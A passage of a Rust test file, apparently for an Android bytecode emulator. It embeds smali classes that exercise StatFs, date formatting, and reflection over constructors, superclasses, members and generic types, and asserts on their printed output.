    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :copied
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_cloned_bundle_has_its_own_map_of_the_same_values() {
    assert_eq!(run_text("Ltest/BundleClone;", BUNDLE_CLONE_SMALI), "01same");
}

const STAT_FS_SMALI: &str = r#".class public Ltest/Space;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 8
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    new-instance v1, Landroid/os/StatFs;
    const-string v2, "/data"
    invoke-direct {v1, v2}, Landroid/os/StatFs;-><init>(Ljava/lang/String;)V
    invoke-virtual {v1}, Landroid/os/StatFs;->getBlockSize()I
    move-result v2
    int-to-long v2, v2
    invoke-virtual {v1}, Landroid/os/StatFs;->getAvailableBlocks()I
    move-result v4
    int-to-long v4, v4
    mul-long/2addr v2, v4
    invoke-virtual {v1}, Landroid/os/StatFs;->getAvailableBytes()J
    move-result-wide v4
    cmp-long v2, v2, v4
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Landroid/os/StatFs;->getTotalBytes()J
    move-result-wide v2
    cmp-long v2, v2, v4
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    :try_start
    const-string v2, "/data/none"
    invoke-virtual {v1, v2}, Landroid/os/StatFs;->restat(Ljava/lang/String;)V
    :try_end
    .catch Ljava/lang/IllegalArgumentException; {:try_start .. :try_end} :bad
    goto :done
    :bad
    move-exception v2
    invoke-virtual {v2}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :done
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn stat_fs_tells_the_space_of_the_data_partition() {
    assert_eq!(
        run_text("Ltest/Space;", STAT_FS_SMALI),
        "01Invalid path: /data/none"
    );
}

const UTC_DATE_SMALI: &str = r".class public Ltest/UtcDate;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 3
    # 2024-02-29T12:00:00Z
    const-wide v0, 0x18df4bc5600L
    invoke-static {v0, v1}, Ljava/time/Instant;->ofEpochMilli(J)Ljava/time/Instant;
    move-result-object v0
    sget-object v1, Ljava/time/ZoneOffset;->UTC:Ljava/time/ZoneOffset;
    invoke-virtual {v0, v1}, Ljava/time/Instant;->atOffset(Ljava/time/ZoneOffset;)Ljava/time/OffsetDateTime;
    move-result-object v0
    invoke-virtual {v0}, Ljava/time/OffsetDateTime;->toLocalDateTime()Ljava/time/LocalDateTime;
    move-result-object v0
    sget-object v1, Ljava/time/format/DateTimeFormatter;->ISO_LOCAL_DATE:Ljava/time/format/DateTimeFormatter;
    invoke-virtual {v0, v1}, Ljava/time/LocalDateTime;->format(Ljava/time/format/DateTimeFormatter;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

#[test]
fn an_instant_has_its_iso_date_in_utc() {
    assert_eq!(run_text("Ltest/UtcDate;", UTC_DATE_SMALI), "2024-02-29");
}

const CTORS_SMALI: &str = r".class public Ltest/Ctors;
.super Ljava/lang/Object;

.method private constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public constructor <init>(ILjava/lang/String;)V
    .registers 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method
";

const NO_NULLARY_SMALI: &str = r".class public Ltest/NoNullary;
.super Ltest/Ctors;

.method public constructor <init>(ILjava/lang/String;)V
    .registers 3
    invoke-direct {p0, p1, p2}, Ltest/Ctors;-><init>(ILjava/lang/String;)V
    return-void
.end method
";

const APP_IFACE_SMALI: &str = r".class public interface abstract Ltest/AppIface;
.super Ljava/lang/Object;
";

const FIND_CTORS_SMALI: &str = r#".class public Ltest/FindCtors;
.super Ljava/lang/Object;

# Appends the parameter count of the constructor, or the message of the exception.
.method static find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    .registers 6
    :try_start
    if-eqz p3, :declared
    invoke-virtual {p1, p2}, Ljava/lang/Class;->getConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v0
    goto :found
    :declared
    invoke-virtual {p1, p2}, Ljava/lang/Class;->getDeclaredConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v0
    :try_end
    .catch Ljava/lang/NoSuchMethodException; {:try_start .. :try_end} :missing
    :found
    invoke-virtual {v0}, Ljava/lang/reflect/Constructor;->getParameterTypes()[Ljava/lang/Class;
    move-result-object v0
    array-length v0, v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    goto :end
    :missing
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/NoSuchMethodException;->getMessage()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :end
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 9
    const/4 v7, 0x0
    const/4 v6, 0x1
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/Ctors;
    const-class v2, Ltest/NoNullary;
    const/4 v3, 0x0
    # The private constructor is declared, but not public; a subclass does not inherit it.
    invoke-static {v0, v1, v3, v7}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    invoke-static {v0, v1, v3, v6}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    invoke-static {v0, v2, v3, v7}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V

    const/4 v4, 0x2
    new-array v3, v4, [Ljava/lang/Class;
    # A null parameter type.
    invoke-static {v0, v2, v3, v7}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    sget-object v4, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    aput-object v4, v3, v7
    const-class v5, Ljava/lang/String;
    aput-object v5, v3, v6
    invoke-static {v0, v2, v3, v6}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    # Parameters match by class, not by assignability.
    const-class v5, Ljava/lang/CharSequence;
    aput-object v5, v3, v6
    invoke-static {v0, v2, v3, v7}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V

    # Interfaces and arrays have none; ClassLoader's is protected.
    const/4 v3, 0x0
    const-class v5, Ltest/AppIface;
    invoke-static {v0, v5, v3, v7}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    const-class v5, Ljava/util/List;
    invoke-static {v0, v5, v3, v7}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    const-class v5, [I
    invoke-static {v0, v5, v3, v7}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V
    const-class v5, Ljava/lang/ClassLoader;
    invoke-static {v0, v5, v3, v6}, Ltest/FindCtors;->find(Ljava/lang/StringBuilder;Ljava/lang/Class;[Ljava/lang/Class;Z)V

    invoke-virtual {v1}, Ljava/lang/Class;->getDeclaredConstructors()[Ljava/lang/reflect/Constructor;
    move-result-object v5
    array-length v5, v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Ljava/lang/Class;->getConstructors()[Ljava/lang/reflect/Constructor;
    move-result-object v5
    array-length v6, v5
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    aget-object v5, v5, v7
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v5, "\n"
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :try_start
    invoke-virtual {v2}, Ljava/lang/Class;->newInstance()Ljava/lang/Object;
    :try_end
    .catch Ljava/lang/InstantiationException; {:try_start .. :try_end} :no_instance
    goto :end
    :no_instance
    move-exception v5
    invoke-virtual {v5}, Ljava/lang/InstantiationException;->getMessage()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :end
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_constructor_lookup_finds_it_or_throws() {
    let sources = [
        ("Ctors.smali", CTORS_SMALI),
        ("NoNullary.smali", NO_NULLARY_SMALI),
        ("AppIface.smali", APP_IFACE_SMALI),
        ("FindCtors.smali", FIND_CTORS_SMALI),
    ];
    let text = run_texts("Ltest/FindCtors;", &sources);
    let expected = [
        "0",
        "test.Ctors.<init> []",
        "test.NoNullary.<init> []",
        "parameter type is null",
        "2",
        "test.NoNullary.<init> [int, interface java.lang.CharSequence]",
        "test.AppIface.<init> []",
        "java.util.List.<init> []",
        "[I.<init> []",
        "java.lang.ClassLoader.<init> []",
        "21public test.Ctors(int,java.lang.String)",
        "java.lang.Class<test.NoNullary> has no zero argument constructor",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

const APP_ACTIVITY_SMALI: &str = r".class public Ltest/AppActivity;
.super Landroid/app/Activity;
";

const SUPERCLASSES_SMALI: &str = r#".class public Ltest/Superclasses;
.super Ljava/lang/Object;

# Appends the class and its superclasses.
.method static walk(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    .registers 4
    :next
    if-eqz p1, :end
    invoke-virtual {p1}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v0, " "
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Ljava/lang/Class;->getSuperclass()Ljava/lang/Class;
    move-result-object p1
    goto :next
    :end
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 3
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/NoNullary;
    invoke-static {v0, v1}, Ltest/Superclasses;->walk(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v1, Ltest/AppActivity;
    invoke-static {v0, v1}, Ltest/Superclasses;->walk(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v1, Ltest/AppIface;
    invoke-static {v0, v1}, Ltest/Superclasses;->walk(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v1, Ljava/util/List;
    invoke-static {v0, v1}, Ltest/Superclasses;->walk(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v1, [Ltest/NoNullary;
    invoke-static {v0, v1}, Ltest/Superclasses;->walk(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    sget-object v1, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    invoke-static {v0, v1}, Ltest/Superclasses;->walk(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn a_class_tells_its_superclass() {
    let sources = [
        ("Ctors.smali", CTORS_SMALI),
        ("NoNullary.smali", NO_NULLARY_SMALI),
        ("AppIface.smali", APP_IFACE_SMALI),
        ("AppActivity.smali", APP_ACTIVITY_SMALI),
        ("Superclasses.smali", SUPERCLASSES_SMALI),
    ];
    let text = run_texts("Ltest/Superclasses;", &sources);
    let expected = [
        "test.NoNullary test.Ctors java.lang.Object ",
        "test.AppActivity android.app.Activity android.view.ContextThemeWrapper \
         android.content.ContextWrapper android.content.Context java.lang.Object ",
        "test.AppIface ",
        "java.util.List ",
        "[Ltest.NoNullary; java.lang.Object ",
        "int ",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

const MEMBERS_SMALI: &str = r".class public abstract Ltest/Members;
.super Landroid/app/Activity;
.implements Ljava/lang/Runnable;
.implements Ltest/AppIface;
.implements Ljava/lang/Comparable;

.field private transient plain:I
.field static final synthetic hidden:Ljava/lang/String;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/app/Activity;-><init>()V
    return-void
.end method

.method public static synthetic bridge(I)V
    .registers 1
    return-void
.end method
";

const MEMBER_QUERIES_SMALI: &str = r#".class public Ltest/MemberQueries;
.super Ljava/lang/Object;

# Appends the modifiers of a member and whether it is synthetic.
.method static member(Ljava/lang/StringBuilder;Ljava/lang/reflect/Member;)V
    .registers 3
    invoke-interface {p1}, Ljava/lang/reflect/Member;->getModifiers()I
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v0, " "
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-interface {p1}, Ljava/lang/reflect/Member;->isSynthetic()Z
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

# Appends the modifiers of a class and its interfaces.
.method static type(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    .registers 3
    invoke-virtual {p1}, Ljava/lang/Class;->getModifiers()I
    move-result v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Ljava/lang/Class;->getInterfaces()[Ljava/lang/Class;
    move-result-object v0
    invoke-static {v0}, Ljava/util/Arrays;->toString([Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method static message(Ljava/lang/StringBuilder;Ljava/lang/Throwable;)V
    .registers 3
    invoke-virtual {p1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 7
    const/4 v5, 0x0
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-class v1, Ltest/Members;

    const-string v2, "plain"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v3
    invoke-static {v0, v3}, Ltest/MemberQueries;->member(Ljava/lang/StringBuilder;Ljava/lang/reflect/Member;)V
    invoke-virtual {v3}, Ljava/lang/reflect/Field;->getGenericType()Ljava/lang/reflect/Type;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Ljava/lang/Class;->getGenericSuperclass()Ljava/lang/reflect/Type;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v3, "\n"
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v2, "hidden"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v3
    invoke-static {v0, v3}, Ltest/MemberQueries;->member(Ljava/lang/StringBuilder;Ljava/lang/reflect/Member;)V
    invoke-virtual {v1}, Ljava/lang/Class;->getDeclaredMethods()[Ljava/lang/reflect/Method;
    move-result-object v3
    aget-object v3, v3, v5
    invoke-static {v0, v3}, Ltest/MemberQueries;->member(Ljava/lang/StringBuilder;Ljava/lang/reflect/Member;)V
    const/4 v2, 0x0
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;
    move-result-object v3
    invoke-static {v0, v3}, Ltest/MemberQueries;->member(Ljava/lang/StringBuilder;Ljava/lang/reflect/Member;)V

    invoke-static {v0, v1}, Ltest/MemberQueries;->type(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v3, Ltest/AppIface;
    invoke-static {v0, v3}, Ltest/MemberQueries;->type(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v3, [Ltest/AppIface;
    invoke-static {v0, v3}, Ltest/MemberQueries;->type(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    const-class v3, Ljava/util/ArrayList;
    invoke-static {v0, v3}, Ltest/MemberQueries;->type(Ljava/lang/StringBuilder;Ljava/lang/Class;)V
    sget-object v3, Ljava/lang/Integer;->TYPE:Ljava/lang/Class;
    invoke-static {v0, v3}, Ltest/MemberQueries;->type(Ljava/lang/StringBuilder;Ljava/lang/Class;)V

    # A private member is declared, but not public.
    const-string v2, "plain"
    :try_a
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    :end_a
    .catch Ljava/lang/NoSuchFieldException; {:try_a .. :end_a} :miss_a
    return-object v2
    :miss_a
    move-exception v3
    invoke-static {v0, v3}, Ltest/MemberQueries;->message(Ljava/lang/StringBuilder;Ljava/lang/Throwable;)V
    const-string v2, "none"
    :try_b
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    :end_b
    .catch Ljava/lang/NoSuchFieldException; {:try_b .. :end_b} :miss_b
    return-object v2
    :miss_b
    move-exception v3
    invoke-static {v0, v3}, Ltest/MemberQueries;->message(Ljava/lang/StringBuilder;Ljava/lang/Throwable;)V
    const/4 v4, 0x1
    new-array v4, v4, [Ljava/lang/Class;
    const-class v3, Ljava/lang/String;
    aput-object v3, v4, v5
    const-string v2, "bridge"
    :try_c
    invoke-virtual {v1, v2, v4}, Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    :end_c
    .catch Ljava/lang/NoSuchMethodException; {:try_c .. :end_c} :miss_c
    return-object v2
    :miss_c
    move-exception v3
    invoke-static {v0, v3}, Ltest/MemberQueries;->message(Ljava/lang/StringBuilder;Ljava/lang/Throwable;)V
    const-string v2, "onCreate"
    const/4 v4, 0x0
    :try_d
    invoke-virtual {v1, v2, v4}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    :end_d
    .catch Ljava/lang/NoSuchMethodException; {:try_d .. :end_d} :miss_d
    return-object v2
    :miss_d
    move-exception v3
    invoke-static {v0, v3}, Ltest/MemberQueries;->message(Ljava/lang/StringBuilder;Ljava/lang/Throwable;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn members_and_interfaces_come_from_the_dex_file() {
    let sources = [
        ("AppIface.smali", APP_IFACE_SMALI),
        ("Members.smali", MEMBERS_SMALI),
        ("MemberQueries.smali", MEMBER_QUERIES_SMALI),
    ];
    let text = run_texts("Ltest/MemberQueries;", &sources);
    let expected = [
        "130 false",
        "intclass android.app.Activity",
        "4120 true",
        "4105 true",
        "1 false",
        "1025[interface java.lang.Runnable, interface test.AppIface, interface java.lang.Comparable]",
        "1537[]",
        "1041[interface java.lang.Cloneable, interface java.io.Serializable]",
        // In the order of the SDK stubs; `ArrayList` declares `Cloneable` third.
        "1[interface java.lang.Cloneable, interface java.util.List, \
         interface java.util.RandomAccess, interface java.io.Serializable]",
        "1041[]",
        "plain",
        "No field none in class Ltest/Members;",
        "test.Members.bridge [class java.lang.String]",
        "test.Members.onCreate []",
    ];
    assert_eq!(text.lines().collect::<Vec<_>>(), expected);
}

const GENERIC_SMALI: &str = r#".class public abstract Ltest/Generic;
.super Ljava/util/ArrayList;
.implements Ljava/lang/Comparable;
.annotation system Ldalvik/annotation/Signature;
    value = {
        "<T:Ljava/lang/Number;:Ljava/lang/Comparable<",
        "TT;>;>Ljava/util/ArrayList<TT;>;Ljava/lang/Comparable<[TT;>;"
    }
.end annotation

.field urls:Ljava/util/Set;
    .annotation system Ldalvik/annotation/Signature;
        value = { "Ljava/util/Set<Ljava/lang/String;>;" }
    .end annotation
.end field
.field entry:Ljava/util/Map$Entry;
    .annotation system Ldalvik/annotation/Signature;
        value = { "Ljava/util/Map$Entry<-TT;+[[I>;" }
    .end annotation
.end field

.method abstract pick(Ljava/util/List;I)Ljava/lang/Object;
    .annotation system Ldalvik/annotation/Signature;
        value = { "<E:Ljava/lang/Object;>(Ljava/util/List<*>;I)TE;" }
    .end annotation
.end method
"#;

/// An app's own `Set<String>`, as gson has one.
const OWN_TYPE_SMALI: &str = r".class public Ltest/OwnType;
.super Ljava/lang/Object;
.implements Ljava/lang/reflect/ParameterizedType;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public getRawType()Ljava/lang/reflect/Type;
    .registers 2
    const-class v0, Ljava/util/Set;
    return-object v0
.end method

.method public getOwnerType()Ljava/lang/reflect/Type;
    .registers 2
    const/4 v0, 0x0
    return-object v0
.end method

.method public getActualTypeArguments()[Ljava/lang/reflect/Type;
    .registers 4
    const/4 v0, 0x1
    new-array v0, v0, [Ljava/lang/reflect/Type;
    const/4 v1, 0x0
    const-class v2, Ljava/lang/String;
    aput-object v2, v0, v1
    return-object v0
.end method
";

const GENERIC_QUERIES_SMALI: &str = r#".class public Ltest/GenericQueries;
.super Ljava/lang/Object;

.method static line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    .registers 3
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    const-string v0, "\n"
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method static list(Ljava/lang/StringBuilder;[Ljava/lang/Object;)V
    .registers 3
    invoke-static {p1}, Ljava/util/Arrays;->toString([Ljava/lang/Object;)Ljava/lang/String;
    move-result-object v0
    invoke-static {p0, v0}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    return-void
.end method

.method static flag(Ljava/lang/StringBuilder;Z)V
    .registers 3
    invoke-static {p1}, Ljava/lang/Boolean;->valueOf(Z)Ljava/lang/Boolean;
    move-result-object v0
    invoke-static {p0, v0}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    return-void
.end method

.method static field(Ljava/lang/String;)Ljava/lang/reflect/ParameterizedType;
    .registers 2
    const-class v0, Ltest/Generic;
    invoke-virtual {v0, p0}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/reflect/Field;->getGenericType()Ljava/lang/reflect/Type;
    move-result-object v0
    check-cast v0, Ljava/lang/reflect/ParameterizedType;
    return-object v0
.end method

.method public static run()Ljava/lang/String;
    .registers 9
    const/4 v7, 0x0
    const/4 v6, 0x1
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v1, "urls"
    invoke-static {v1}, Ltest/GenericQueries;->field(Ljava/lang/String;)Ljava/lang/reflect/ParameterizedType;
    move-result-object v1
    invoke-static {v0, v1}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v1}, Ljava/lang/reflect/ParameterizedType;->getRawType()Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v1}, Ljava/lang/reflect/ParameterizedType;->getOwnerType()Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v1}, Ljava/lang/reflect/ParameterizedType;->getActualTypeArguments()[Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->list(Ljava/lang/StringBuilder;[Ljava/lang/Object;)V
    instance-of v2, v1, Ljava/lang/Class;
    invoke-static {v0, v2}, Ltest/GenericQueries;->flag(Ljava/lang/StringBuilder;Z)V
    instance-of v2, v1, Ltest/OwnType;
    invoke-static {v0, v2}, Ltest/GenericQueries;->flag(Ljava/lang/StringBuilder;Z)V
    new-instance v2, Ltest/OwnType;
    invoke-direct {v2}, Ltest/OwnType;-><init>()V
    invoke-virtual {v1, v2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->flag(Ljava/lang/StringBuilder;Z)V
    const-string v2, "urls"
    invoke-static {v2}, Ltest/GenericQueries;->field(Ljava/lang/String;)Ljava/lang/reflect/ParameterizedType;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/Object;->hashCode()I
    move-result v2
    invoke-virtual {v1}, Ljava/lang/Object;->hashCode()I
    move-result v3
    sub-int/2addr v2, v3
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "entry"
    invoke-static {v1}, Ltest/GenericQueries;->field(Ljava/lang/String;)Ljava/lang/reflect/ParameterizedType;
    move-result-object v1
    invoke-interface {v1}, Ljava/lang/reflect/Type;->getTypeName()Ljava/lang/String;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v1}, Ljava/lang/reflect/ParameterizedType;->getOwnerType()Ljava/lang/reflect/Type;
    move-result-object v2
    invoke-static {v0, v2}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v1}, Ljava/lang/reflect/ParameterizedType;->getActualTypeArguments()[Ljava/lang/reflect/Type;
    move-result-object v1
    aget-object v2, v1, v6
    check-cast v2, Ljava/lang/reflect/WildcardType;
    invoke-interface {v2}, Ljava/lang/reflect/WildcardType;->getLowerBounds()[Ljava/lang/reflect/Type;
    move-result-object v3
    invoke-static {v0, v3}, Ltest/GenericQueries;->list(Ljava/lang/StringBuilder;[Ljava/lang/Object;)V
    invoke-interface {v2}, Ljava/lang/reflect/WildcardType;->getUpperBounds()[Ljava/lang/reflect/Type;
    move-result-object v3
    aget-object v3, v3, v7
    check-cast v3, Ljava/lang/reflect/GenericArrayType;
    invoke-interface {v3}, Ljava/lang/reflect/GenericArrayType;->getGenericComponentType()Ljava/lang/reflect/Type;
    move-result-object v3
    invoke-static {v0, v3}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V

    # The variable the field names is the one its class declares.
    aget-object v2, v1, v7
    check-cast v2, Ljava/lang/reflect/WildcardType;
    invoke-interface {v2}, Ljava/lang/reflect/WildcardType;->getLowerBounds()[Ljava/lang/reflect/Type;
    move-result-object v2
    aget-object v2, v2, v7
    check-cast v2, Ljava/lang/reflect/TypeVariable;
    invoke-interface {v2}, Ljava/lang/reflect/TypeVariable;->getBounds()[Ljava/lang/reflect/Type;
    move-result-object v3
    invoke-static {v0, v3}, Ltest/GenericQueries;->list(Ljava/lang/StringBuilder;[Ljava/lang/Object;)V
    invoke-interface {v2}, Ljava/lang/reflect/TypeVariable;->getGenericDeclaration()Ljava/lang/reflect/GenericDeclaration;
    move-result-object v3
    invoke-static {v0, v3}, Ltest/GenericQueries;->line(Ljava/lang/StringBuilder;Ljava/lang/Object;)V
    invoke-interface {v3}, Ljava/lang/reflect/GenericDeclaration;->getTypeParameters()[Ljava/lang/reflect/TypeVariable;
    move-result-object v3
    aget-object v3, v3, v7
    invoke-virtual {v3, v2}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v2
